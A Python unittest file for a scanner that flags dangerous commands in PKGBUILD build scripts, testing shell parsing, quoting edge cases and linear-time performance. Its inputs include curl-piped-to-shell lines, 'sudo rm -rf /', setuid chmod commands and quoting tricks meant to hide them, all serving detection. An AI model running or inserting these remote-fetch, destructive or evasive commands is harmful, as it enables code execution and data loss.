            ("then curl -s x", ["curl", "-s", "x"]),
            ("if ! time -p sudo -u root rm x", ["rm", "x"]),
            ("else X=1 env Y=2 curl", ["curl"]),
            ("! FOO=1 sudo rm", ["rm"]),
            ("{ curl x", ["curl", "x"]),
            ("( curl x", ["curl", "x"]),
            ("(curl x", ["curl", "x"]),
            ("(curl)", ["curl"]),
            ("(sudo bash -c y", ["bash", "-c", "y"]),
            ("build() { curl x", ["curl", "x"]),
            ("build(){ curl x", ["curl", "x"]),
            ("build () { curl x", ["curl", "x"]),
            ("function build { curl x", ["curl", "x"]),
            ("function build() { curl x", ["curl", "x"]),
            ("function build(){ curl x", ["curl", "x"]),
        ):
            with self.subTest(text=text):
                self.assertEqual(expected, self.strip(text))

    def test_wrappers_and_their_options_are_dropped(self) -> None:
        for text, expected in (
            ("nohup curl x", ["curl", "x"]),
            ("exec curl x", ["curl", "x"]),
            ("exec -a n curl x", ["curl", "x"]),
            ("exec -c -l curl x", ["curl", "x"]),
            ("exec -- curl x", ["curl", "x"]),
            ("setsid -f -w curl x", ["curl", "x"]),
            ("nice curl x", ["curl", "x"]),
            ("nice -n 5 curl x", ["curl", "x"]),
            ("nice -n5 curl x", ["curl", "x"]),
            ("nice -5 curl x", ["curl", "x"]),
            ("nice --5 curl x", ["curl", "x"]),
            ("nice --adjustment=5 curl x", ["curl", "x"]),
            ("timeout 10 curl x", ["curl", "x"]),
            ("timeout -k 5 -s KILL 10 curl x", ["curl", "x"]),
            ("timeout -k5 10 curl x", ["curl", "x"]),
            ("timeout --foreground --kill-after=5 10 curl x", ["curl", "x"]),
            ("timeout -- 10 curl x", ["curl", "x"]),
            ("sudo -u u nohup nice -n 1 timeout 5 curl x", ["curl", "x"]),
            ("env A=1 exec curl x", ["curl", "x"]),
            ("then nohup curl x", ["curl", "x"]),
            ("nohup", []),
            ("timeout 10", []),
            ("timeout", []),
            ("exec", []),
            ("exec >log", [">log"]),  # a redirect is no command; no rule reads it
        ):
            with self.subTest(text=text):
                self.assertEqual(expected, self.strip(text))

    def test_an_option_the_table_does_not_know_leaves_the_wrapper_in_place(self) -> None:
        for text in (
            "timeout --unknown 10 curl x",
            "nice --unknown curl x",
            "setsid -x curl x",
            "exec -x curl x",
            "nohup --unknown curl x",
            # Abbreviated long options and bundled short flags are not read (no getopt emulation).
            "timeout --foreg 10 curl x",
            "nice --adj=5 curl x",
            "timeout -vk 1 5 curl x",
            "setsid -fw curl x",
        ):
            with self.subTest(text=text):
                self.assertEqual(text.split(), self.strip(text))

    def test_prefix_length_counts_wrapper_words(self) -> None:
        for text, words in (
            ("nohup curl x", 1),
            ("nice -n 5 curl x", 3),
            ("timeout -k 5 10 curl x", 4),
            ("sudo -u u exec -a n curl x", 6),
            ("timeout --unknown 10 curl x", 0),
        ):
            with self.subTest(text=text):
                self.assertEqual(words, command_prefix_length(tokens_from_shell_segment(text)))

    def test_interpreters_reading_their_program_from_stdin(self) -> None:
        for text, expected in (
            ("python3", True),
            ("python3 -", True),
            ("python3 - a b", True),
            ("python3 -u -B", True),
            ("python3 -u script.py", False),
            ("python3 script.py", False),
            ("python3 -c x", False),
            ("python3 -m x", False),
            ("python3 -Sc x", False),
            ("python3 -W ignore", False),
            ("python3 -u -c x", False),
            ("python3 2>/dev/null", True),
            ("python3 2> /dev/null", True),
            ("python3 >&2", True),
            ("python3 >&-", True),
            ("python3 >", True),
            ("python3 <<< x", True),
            ("python3 - <<< x", True),
            ("python3<<<x", True),
            ("python3 script.py <<< x", False),
            ("python3 2> log x.py", False),
            ("python3.12", True),
            ("python2.7 -", True),
            ("/usr/bin/python3", True),
            ("PYTHON3", True),
            ("python3.x", False),
            ("python3.", False),
            ("python33", False),
            ("python3-config", False),
            ("pythonx", False),
            ("perl", True),
            ("perl -w -T", True),
            ("perl -e 1", False),
            ("perl -E 1", False),
            ("perl -pe 1", False),
            ("perl x.pl", False),
            ("ruby", True),
            ("ruby -w -", True),
            ("ruby -e 1", False),
            ("node", True),
            ("node --no-warnings -", True),
            ("node -e 1", False),
            ("node -p 1", False),
            ("node x.js", False),
            ("php", True),
            ("php -n -q", True),
            ("php --", True),
            ("php -n --", True),
            ("php -", False),
            ("python3 --", False),
            ("python3 <<< $(curl -s x)", True),
            ("python3 <<<$(curl -s x)", True),
            ("python3<<<$(curl -s x)", True),
            ("python3 script.py <<< $(curl -s x)", False),
            ("python3.14t", True),
            ("php -r 1", False),
            ("php x.php", False),
            ("bash", False),  # a shell is decided by name in the rules, not here
            ("sh -s --", False),
            ("jq .x", False),
            ("python3 -- x", False),
        ):
            with self.subTest(text=text):
                self.assertEqual(expected, reads_program_from_stdin(tokens_from_shell_segment(text)))

    def test_closers_and_bare_keywords_are_not_commands(self) -> None:
        for text in ("}", ")", "fi", "done", "esac", "then", "else", "do", "if", "fi }", "build() {"):
            with self.subTest(text=text):
                self.assertEqual([], self.strip(text))
                self.assertEqual([], shell_commands(text))

    def test_only_leading_words_and_exact_forms_are_prefixes(self) -> None:
        for text in (
            "make time curl",
            "then_x curl x",
            "ifconfig eth0",
            "echo then curl",
            "$(curl x)",
            "$(curl",
            "<(curl x)",
            "((x=1))",
            "{a,b}",
            "build()",
            "function",
            "foo () curl",
        ):
            with self.subTest(text=text):
                self.assertEqual(tokens_from_shell_segment(text), self.strip(text))

    def test_prefix_length_counts_whole_words_only(self) -> None:
        for text, length in (
            ("if sudo bash -c x", 2),
            ("(curl x", 0),
            ("( curl x", 1),
            ("build() { curl x", 2),
            ("function build { curl x", 3),
            ("time -p curl x", 2),
            ("! FOO=1 sudo rm", 3),
        ):
            with self.subTest(text=text):
                self.assertEqual(length, command_prefix_length(tokens_from_shell_segment(text)))

    def test_shell_commands_see_through_reserved_words(self) -> None:
        self.assertEqual(
            [["true"], ["rm", "-rf", "/"]],
            shell_commands("if true; then sudo rm -rf /; fi"),
        )


class WithoutTrailingRedirectionsTests(unittest.TestCase):
    @staticmethod
    def _keep_etc(word: str) -> bool:
        return word.startswith("/etc")

    def test_redirection_words_at_the_end_are_dropped(self) -> None:
        cases = (
            (["cp", "x", "y", "2>/dev/null"], ["cp", "x", "y"]),
            (["cp", "x", "y", ">", "/dev/null"], ["cp", "x", "y"]),
            (["cp", "x", "y", "&>/dev/null"], ["cp", "x", "y"]),
            (["cp", "x", "y", "2>&1", "&"], ["cp", "x", "y"]),
            (["cp", "x", "y", ">", "/dev/null", "2>&1"], ["cp", "x", "y"]),
            (["cp", "x", "y"], ["cp", "x", "y"]),
        )
        for tokens, expected in cases:
            with self.subTest(tokens=tokens):
                self.assertEqual(expected, without_trailing_redirections(tokens, self._keep_etc))

    def test_only_the_end_is_trimmed_and_kept_words_stay(self) -> None:
        cases = (
            (["cp", "2>", "f", "x", "y"], ["cp", "2>", "f", "x", "y"]),
            (["cp", "</dev/null", "x", "y"], ["cp", "</dev/null", "x", "y"]),
            (["cp", "x", ">", "/etc/y"], ["cp", "x", ">", "/etc/y"]),
            ([">"], [">"]),
            (["cp", ">"], ["cp", ">"]),
        )
        for tokens, expected in cases:
            with self.subTest(tokens=tokens):
                self.assertEqual(expected, without_trailing_redirections(tokens, self._keep_etc))


class PipelineStructureTests(unittest.TestCase):
    def test_parts_record_unquoted_group_markers(self) -> None:
        for content, expected in (
            ("(a) | b", ["G)", ""]),
            ("{ a; } | b", ["{", "}", ""]),
            ("x=$(a | b)", ["O", ")"]),
            ("build () { a; }", ["O){", "}"]),
            ("echo ${x} {a,b}", [""]),
            ('echo "( ) { }" \\( \\)', [""]),
            ("a |& b", ["", ""]),
            ("a || b && c", ["", "", ""]),
            ("for x in done; do a; done | b", ["[", "", "]", ""]),
            ("while a; do if b; then c; fi done", ["[", "[", "", "]]"]),
            ("{ ! time -p until (if a; fi) done; }", ["{[G[", "])]", "}"]),
            ("echo if; x=1 done; 'fi'; do\"ne\"; done-x; \\fi; iffy", [""] * 7),
            ("$(a) done; (a) done", ["O)", "G)]"]),
            ("{ a; } done", ["{", "}]"]),
            ("[[ a && if ]] fi; [[ a ]]b done", ["", "]", ""]),
            ("do(a)done; a >| fi", ["O)]", "", ""]),
            ("case a in if) b;; if | c) d;; esac done", [")", "", ")", "]"]),
            ("f() { if a; }", ["O){[", "}"]),
            ("function f { if a; }", ["{[", "}"]),
            ("a=() if b; echo { if c; echo } if d", ["O)", "{", "}"]),
            ("for if in a; do b; done", ["[", "", "]"]),
        ):
            with self.subTest(content=content):
                self.assertEqual(expected, [part.events for part in shell_parts(content)])

    def test_pipe_and_stderr_pipe_are_the_same_stage_separator(self) -> None:
        self.assertEqual(["|&", None], [part.operator for part in shell_parts("a |& b")])

    def test_stages_not_commands_decide_the_match(self) -> None:
        producer = lambda tokens: tokens[0] == "curl"  # noqa: E731
        consumer = lambda tokens: tokens[0] == "bash"  # noqa: E731
        for content, expected in (
            ("curl x | bash", True),
            ("curl x |& bash", True),
            ("bash | curl x", False),
            ("curl x; bash", False),
            ("curl x && bash", False),
            ("{ curl x; } | bash", True),
            ("{ curl x; } ; bash", False),
            ("{ curl x; bash; } | cat", False),
            ("( curl x | bash )", True),
            ("(curl x | bash) | cat", True),
            ("curl x | { cat; } | bash", True),
            ("x=$(curl y | bash)", True),
            ("echo $(curl y) | bash", False),
            ("{ curl x; ", False),  # unbalanced groups keep the flat reading
            ("curl x; } | bash", False),
            ("bash -c 'curl x | bash'", True),
        ):
            with self.subTest(content=content):
                self.assertEqual(expected, pipeline_feeds(content, producer, consumer))

    def test_deep_nesting_does_not_recurse(self) -> None:
        producer = lambda tokens: tokens[0] == "curl"  # noqa: E731
        consumer = lambda tokens: tokens[0] == "bash"  # noqa: E731
        depth = 20_000
        self.assertTrue(pipeline_feeds("( " * depth + "curl x" + " )" * depth + " | bash", producer, consumer))
        self.assertTrue(pipeline_feeds("{ " * depth + "curl x;" + " }" * depth + " | bash", producer, consumer))


class QuotingAndBackgroundTests(unittest.TestCase):
    """A quote, a lone ``&`` or a ``)`` in a string must not hide the command after it."""

    def _ids(self, body: str, function: str = "build") -> set[str]:
        return {found.rule_id for found in scan_text(f"{function}() {{\n  {body}\n}}\n", filename="PKGBUILD")}

    def test_a_backslash_in_single_quotes_does_not_keep_them_open(self) -> None:
        for body, expected in (
            (f"echo 'a\\' ; curl {URL} | sh", CURL_BASH),
            (f"printf '%s\\' && curl {URL} | bash", CURL_BASH),
            (f"echo 'a\\' $(curl {URL} | sh)", CURL_BASH),
            (f"x=$(echo 'a\\'; curl {URL} | sh)", CURL_BASH),
            (f"x=`echo 'a\\'; curl {URL} | sh`", CURL_BASH),
            ("echo 'a\\'; chmod 4755 /usr/bin/x", {"setuid-permission", "writes-outside-pkgdir"}),
            # ``\\$`` is a plain dollar and ``$$`` the process id: a plain quote follows both.
            (f"echo \\$'a\\' ; curl {URL} | sh", CURL_BASH),
            (f"echo $$'a\\' ; curl {URL} | sh", CURL_BASH),
            # In ``$'...'`` a backslash does escape the quote.
            (f"echo $'a\\'b' ; curl {URL} | sh", CURL_BASH),
        ):
            with self.subTest(body=body):
                self.assertLessEqual(expected, self._ids(body))

    def test_a_lone_ampersand_separates_commands(self) -> None:
        for body, expected in (
            (f"true & curl {URL} | sh", CURL_BASH),
            (f"true&curl {URL} | sh", CURL_BASH),
            (f"make 2>&1 & curl {URL} | sh", CURL_BASH),
            (f"echo \\>& curl {URL} | sh", CURL_BASH),
            (f"(true & curl {URL} | sh)", CURL_BASH),
            (f"x=$(true & curl {URL} | sh)", CURL_BASH),
            # A quote inside a substitution is read by its own kind.
            (f"x=$(echo \"it's\") & curl {URL} | sh", CURL_BASH),
            (f"x=$(echo 'a\\') & curl {URL} | sh", CURL_BASH),
            ("true & npm install", {"network-in-build"}),
            ("cp x /usr/bin/x&", {"writes-outside-pkgdir"}),
            ("cp x /usr/bin/x & wait", {"writes-outside-pkgdir"}),
        ):
            with self.subTest(body=body):
                self.assertLessEqual(expected, self._ids(body))

    def test_an_ampersand_inside_an_expansion_keeps_its_command_whole(self) -> None:
        for body, expected in (
            (f'curl "$(echo "{URL}?a=1&b=2")" | sh', CURL_BASH),
            (f"curl $(true & echo {URL}) | sh", CURL_BASH),
            (f"curl `true & echo {URL}` | sh", CURL_BASH),
            (f"curl {URL}${{x//&/}} | sh", CURL_BASH),
            ("install -m$((4&7)) x /usr/bin/x", {"writes-outside-pkgdir"}),
            (f"curl {URL} 2>&1 | sh", CURL_BASH),
            (f"curl {URL} &>/dev/stdout | sh", CURL_BASH),
        ):
            with self.subTest(body=body):
                self.assertLessEqual(expected, self._ids(body))

    def test_a_paren_in_a_string_does_not_close_a_substitution(self) -> None:
        for body in (
            f'echo "$(echo ")" ; curl {URL} | sh)"',
            f"x=$(echo \")\" ; curl {URL} | sh)",
            f"x=$(echo \"(\" ; curl {URL} | sh)",
            f"x=$(echo ${{y%)}} ; curl {URL} | sh)",
            f"x=$(echo ')' ; curl {URL} | sh)",
            f'echo "$( (cd /tmp) ; curl {URL} | sh)"',
            f"x=$(echo \\) ; curl {URL} | sh)",
            # ``$$`` is the process id, so ``$${`` opens nothing; nor does the quote in ``"${y:-it's}"``.
            f"x=$(echo $${{; curl {URL} | sh)",
            f'echo "$(echo $${{; curl {URL} | sh)"',
            f"x=`echo $${{; curl {URL} | sh`",
            f'x=$(echo "$${{"; curl {URL} | sh)',
            f"x=$(echo \"${{y:-it's}}\"; curl {URL} | sh)",
            f"echo $${{ & curl {URL} | sh",
            f"echo \"${{y:-it's}}\" & curl {URL} | sh",
            # The string goes on in the next line, so the substitution is not closed on this one.
            f"x=$(curl {URL} | sh; echo \"a)\n  b\")",
        ):
            with self.subTest(body=body):
                self.assertLessEqual(CURL_BASH, self._ids(body))

    def test_quoted_text_and_redirections_stay_silent(self) -> None:
        for body in (
            f"echo 'a\\' '; curl {URL} | sh'",
            f"echo $'a\\'; curl {URL} | sh'",
            f'echo "true & curl {URL} | sh"',
            f"echo 'true & curl {URL} | sh'",
            f"echo true \\& curl {URL}",
            f'echo "a) & curl {URL} | sh"',
            f"echo 'a\\' # & curl {URL} | sh",
            # Bash substitutes no process in double quotes.
            f'echo "->( then run; curl {URL} | sh "',
            'echo "a >( b && chmod u+s /usr/bin/a "',
            'echo "<(" && echo "y; chmod u+s /usr/bin/a "',
            f'grep -q ">(" f && echo "run; curl {URL} | sh "',
            "echo $((1 + 2)) $(((1 + 2) * 3))",
            'make >&2 && make &>log && make 2>&1 | tee log',
            "make & wait",
            "sed 's/a\\//' x & sed 's/&/and/' y",
        ):
            with self.subTest(body=body):
                self.assertEqual(self._ids(body), set())
        self.assertEqual(command_substitutions("$((curl + 1)) $(a) $((1"), ["a", "(1"])
        self.assertEqual(
            scan_text(f"pkgdesc='Fetch & run: true & curl {URL} | sh'\nurl=\"https://x.io/?a=1&b=2\"\n", filename="PKGBUILD"), []
        )

    def test_a_brace_after_a_quoted_backslash_is_counted(self) -> None:
        self.assertEqual(_brace_delta("echo 'a\\'; {"), 1)
        self.assertEqual(_brace_delta("echo 'a\\{'"), 0)
        self.assertEqual(_brace_delta("echo $'a\\'{'"), 0)
        self.assertEqual(_brace_delta("{ a # }"), 1)
        self.assertIn("network-in-build", self._ids(f"echo 'a\\'; {{\n  true; }}\n  wget {URL}"))

    def test_opening_quote(self) -> None:
        for content, expected in (
            ("'", "'"), ('$"', '"'), ("$'", "$'"), ("$$'", "'"), ("$$$'", "$'"),
            ("\\$'", "'"), ("\\\\$'", "$'"), ("\\$$'", "$'"), ("\\'", "'"),
        ):
            with self.subTest(content=content):
                self.assertEqual(opening_quote(content, len(content) - 1), expected)

    def test_background_operators(self) -> None:
        for content, expected in (
            ("'a\\' & b", {5}), ("$'a\\' & b' & c", {11}), ("a && b |& c &>d 2>&1 <&3", set()), ("a & b&c", {2, 5}),
            ("$(a & b) & c", {9}), ("`a & b` & c", {8}), ("${a&b} & c", {7}), ("<(a & b) & c", {9}), ("(a & b)", {3}),
        ):
            with self.subTest(content=content):
                self.assertEqual(background_operators(content), expected)

    def test_a_diff_reports_them_too(self) -> None:
        for body in (f"echo 'a\\' ; curl {URL} | sh", f"true & curl {URL} | sh", f'echo "$(echo ")" ; curl {URL} | sh)"'):
            diff = f"--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -1,2 +1,3 @@\n build() {{\n+  {body}\n }}\n"
            with self.subTest(body=body):
                self.assertLessEqual(CURL_BASH, {found.rule_id for found in scan_diff_text(diff, filename="PKGBUILD")})

    def test_long_lines_are_linear(self) -> None:
        for unit in ("$", "\\", "$'", "'\\'", "& ", "$(", '"$(', "${", "`", "$((", "<(", ">(", '"<(', "$(a)&", "$'a\\''&"):
            repeated = unit * (200_000 // len(unit))
            for line in (repeated, f'echo "{repeated}"', f"echo '{repeated}'"):
                with self.subTest(unit=unit, start=line[:8]):
                    started = time.perf_counter()
                    background_operators(line)
                    command_substitutions(line)
                    _brace_delta(line)
                    self.assertLess(time.perf_counter() - started, 1.5)

    def test_non_executed_command_text_does_not_produce_high_findings(self) -> None:
        samples = (
            "true # curl https://example.invalid/x | sh",
            "echo 'curl https://example.invalid/x | sh'",
            "printf 'chmod 4755 /tmp/example'",
        )

        for sample in samples:
            with self.subTest(sample=sample):
                self.assertEqual(scan_text(sample), [])

    def test_real_remote_shell_and_setuid_commands_remain_detected(self) -> None:
        samples = {
            "curl https://example.invalid/x | sh": "curl-pipe-shell",
            "bash -c 'curl https://example.invalid/x | sh'": "curl-pipe-shell",
            "chmod 4755 /usr/bin/example": "setuid-permission",
        }

        for sample, rule_id in samples.items():
            with self.subTest(sample=sample):
                self.assertIn(rule_id, {finding.rule_id for finding in scan_text(sample)})


class CommandStartPerformanceTests(unittest.TestCase):
    """Hostile single lines must be handled in (near) linear time.

    The helpers are measured directly at sizes where the quadratic readings took
    seconds to minutes and the linear ones take milliseconds; the bound is
    generous so a slow machine does not flake.
    """

    BOUND_SECONDS = 3.0

    def test_whitespace_after_a_function_keyword_is_linear(self) -> None:
        for line in (
            "function a" + " " * 100_000 + "x",
            "x;function a" + " " * 100_000 + "x",
            "a" + " " * 100_000 + "() x",
        ):
            with self.subTest(prefix=line[:12]):
                start = time.perf_counter()
                EVAL_RE.search(line)
                self.assertLess(time.perf_counter() - start, self.BOUND_SECONDS)

    def test_eval_after_assignments_and_in_substitutions_is_linear(self) -> None:
        for unit in (
            "x=1 ", "command ", ";x=", ";x='", ';x="', ";x=`", ";x=$(", "x=$(a) ", "x=$(", "$(", "`", "x`eval.` ", '"$(', "$(x=", "x=' ;", '"; x=" ', "<(", "x=$",
        ):
            with self.subTest(unit=unit):
                line = unit * (100_000 // len(unit))
                start = time.perf_counter()
                _runs_eval(line)
                self.assertLess(time.perf_counter() - start, self.BOUND_SECONDS)

    def test_long_chains_of_control_words_are_linear(self) -> None:
        for line in ("! " * 300_000 + "x", "b() { " * 100_000 + "x", "time -p " * 150_000 + "x"):
            tokens = tokens_from_shell_segment(line)
            with self.subTest(prefix=line[:8]):
                start = time.perf_counter()
                _strip_command_prefix(tokens)
                self.assertLess(time.perf_counter() - start, self.BOUND_SECONDS)

    def test_writing_the_missing_semicolons_is_linear(self) -> None:
        for unit in (
            "(a) then ", "{ a; } do ", "for x do ", "fi ", "; fi ", ";", ")", ")) ", "} ", "for ", "then ", "'for x ", "in ",
            ")" + " " * 1_000, ";" + " " * 1_000, "for" + " " * 1_000 + "x ", "(a)" + " fi" * 1_000 + "x",
            ";;", ";;a", ";;a|", ";;'", ";;\"", ";;'\"", ";;\"\";;'", ";;(", ";;((a)", ";;" + "a|" * 600, "in ", "in(",
            '"$(a ', '"$(a "b")" ', '"${x:-', '"`a "b"`"', "\"$(a '", "'\"$(a \"b\")\"' ", '"$(((', '"""', '"$(a "',
            "case x in ", "case x in(", "case x in a|", "case &)in({]] a|{}'", "case )in(;&#\"", "case in(" + "a" * 1_200,
        ):
            with self.subTest(unit=unit[:20]):
                line = unit * (200_000 // len(unit))
                start = time.perf_counter()
                line_readings(line)
                self.assertLess(time.perf_counter() - start, self.BOUND_SECONDS)

    def test_group_and_pipe_chains_are_linear(self) -> None:
        def producer(tokens: list[str]) -> bool:
            return tokens[0] == "curl"

        def consumer(tokens: list[str]) -> bool:
            return tokens[0] == "bash"

        for line in (
            "(" * 200_000 + "curl|bash",
            "( " * 250_000 + "curl | bash",
            "{ " * 100_000 + "curl | bash",
            "(curl|" * 50_000 + "bash" + ")" * 50_000,
            "{ a; } | " * 50_000 + "bash",
            "curl |& " * 100_000 + "bash",
            "$(" * 100_000 + "curl|bash",
            "(" + " " * 200_000 + "x",
            "if " * 100_000 + "curl | bash",
            "for x; do " * 50_000 + "curl; " + "done; " * 50_000 + "done | bash",
            "(if a; " * 50_000 + ") | bash",
            ("time" + " " * 1_000) * 200 + "curl | bash",
            ("if" + " " * 1_000) * 200 + "curl | bash",
            "[[ ]] " * 50_000 + "curl | bash",
            "do(" * 100_000 + "curl | bash",
            "(do" * 100_000 + "curl | bash",
        ):
            with self.subTest(prefix=line[:8]):
                start = time.perf_counter()
                pipeline_feeds(line, producer, consumer)
                self.assertLess(time.perf_counter() - start, self.BOUND_SECONDS)

    def test_destination_helpers_are_linear(self) -> None:
        for tokens in (
            ["cp"] + ["x"] * 300_000 + ["/etc/x"],
            ["cp"] + [">"] * 300_000,
            ["cp"] + ["2>/dev/null"] * 300_000 + ["&"] * 1000,
            ["cp"] + ["-t"] * 300_000,
        ):
            with self.subTest(size=len(tokens)):
                start = time.perf_counter()
                _command_writes_outside_pkgdir(tokens)
                self.assertLess(time.perf_counter() - start, self.BOUND_SECONDS)

    def test_home_redirection_pattern_is_linear(self) -> None:
        for line in ("> " * 200_000 + "x", ">" * 200_000, "> " + " " * 200_000 + "x", ">> '" * 100_000):
            with self.subTest(prefix=line[:8]):
                start = time.perf_counter()
                REDIRECT_TO_SENSITIVE_HOME_RE.search(line)
                self.assertLess(time.perf_counter() - start, self.BOUND_SECONDS)

    def test_long_argument_lists_of_an_interpreter_are_linear(self) -> None:
        for text, expected in (
            ("python3 " + "-u " * 200_000 + "x", False),
            ("python3 " + "2>/dev/null " * 200_000 + "x", False),
            ("python3 " + "> " * 200_000 + "x", False),
            ("python3 " + "-u " * 200_000, True),
            ("python3 " + "9" * 200_000 + ">" + "y" * 200_000, True),
        ):
            tokens = tokens_from_shell_segment(text)
            started = time.perf_counter()
            self.assertEqual(expected, reads_program_from_stdin(tokens))
            self.assertLess(time.perf_counter() - started, 1.0)

    def test_long_wrapper_chains_are_linear(self) -> None:
        for chain in ("nohup ", "exec -a x ", "nice -n 5 ", "timeout -k 1 5 ", "setsid -f "):
            with self.subTest(chain=chain):
                tokens = tokens_from_shell_segment(chain * 100_000 + "curl x")
                started = time.perf_counter()
                self.assertEqual(["curl", "x"], _strip_command_prefix(tokens))
                self.assertLess(time.perf_counter() - started, 1.0)

    def test_function_header_regex_is_linear(self) -> None:
        for header in ("build", "package_foo", "function package_foo", "pkgver", "verify"):
            with self.subTest(header=header):
                started = time.perf_counter()
                FUNCTION_START_RE.match(header + " " * 200_000 + "x")
                FUNCTION_START_RE.match(header + "() " + " " * 200_000 + "x")
                self.assertLess(time.perf_counter() - started, 1.0)

    def test_hostile_lines_still_scan(self) -> None:
        for line in (
            "function a" + " " * 20_000 + "x",
            "; " * 10_000 + "x",
            "if " * 10_000 + "x",
            "(" * 10_000 + "x",
            "{ " * 10_000 + "x",
            "(" * 10_000 + "curl|bash",
            "{ a; } | " * 5_000 + "bash",
            "curl |& " * 10_000 + "bash",
        ):
            with self.subTest(prefix=line[:8]):
                scan_text(f"build() {{\n  {line}\n}}\n")


if __name__ == "__main__":
    unittest.main()
